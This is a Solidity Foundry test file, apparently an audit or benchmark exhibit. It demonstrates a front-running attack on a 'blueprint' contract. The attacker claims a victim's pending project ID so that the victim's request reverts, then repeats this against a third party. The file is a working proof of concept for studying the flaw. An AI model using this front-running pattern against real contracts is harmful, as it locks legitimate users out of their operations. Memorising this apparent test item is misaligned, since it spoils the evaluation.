// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L02b2_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address thirdParty = address(0xF00D);
        bytes32 baselineProject = keccak256("victim-project-before");
        bytes32 targetProject = keccak256("victim-project-frontrun");
        bytes32 secondTarget = keccak256("thirdparty-project-frontrun");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        // Legitimate baseline operation must succeed.
        vm.prank(victim);
        bool okBefore = _probe(
            "proposalRequest",
            address(blueprint),
            abi.encodeCall(
                blueprint.createProjectIDAndProposalRequest,
                (baselineProject, "base64RecParam-before", "https://server.example")
            )
        );
        assertTrue(okBefore, "baseline legitimate request failed");

        // Attacker front-runs the victim's pending targetProject.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(
            targetProject, "attacker-base64RecParam", "https://attacker.example"
        );
        assertEq(blueprint.getLatestUserProjectID(attacker), targetProject, "attacker did not claim project");
        assertTrue(blueprint.getLatestProposalRequestID(attacker) != bytes32(0), "attacker has no requestID");

        // Victim's fresh operation with the same projectId now reverts.
        vm.prank(victim);
        bool okAfter = _probe(
            "proposalRequest",
            address(blueprint),
            abi.encodeCall(
                blueprint.createProjectIDAndProposalRequest,
                (targetProject, "base64RecParam-victim", "https://server.example")
            )
        );
        assertFalse(okAfter, "victim request unexpectedly succeeded after front-run");

        // Victim's latest project remains the baseline, not the hijacked one.
        assertEq(blueprint.getLatestUserProjectID(victim), baselineProject, "victim project state changed");

        // Repeat the attack against a third party to show repeatability.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(
            secondTarget, "attacker-base64RecParam-2", "https://attacker.example/2"
        );
        assertEq(blueprint.getLatestUserProjectID(attacker), secondTarget, "attacker did not claim second project");

        vm.prank(thirdParty);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndProposalRequest(
            secondTarget, "base64RecParam-third", "https://server.example/3"
        );
    }
}
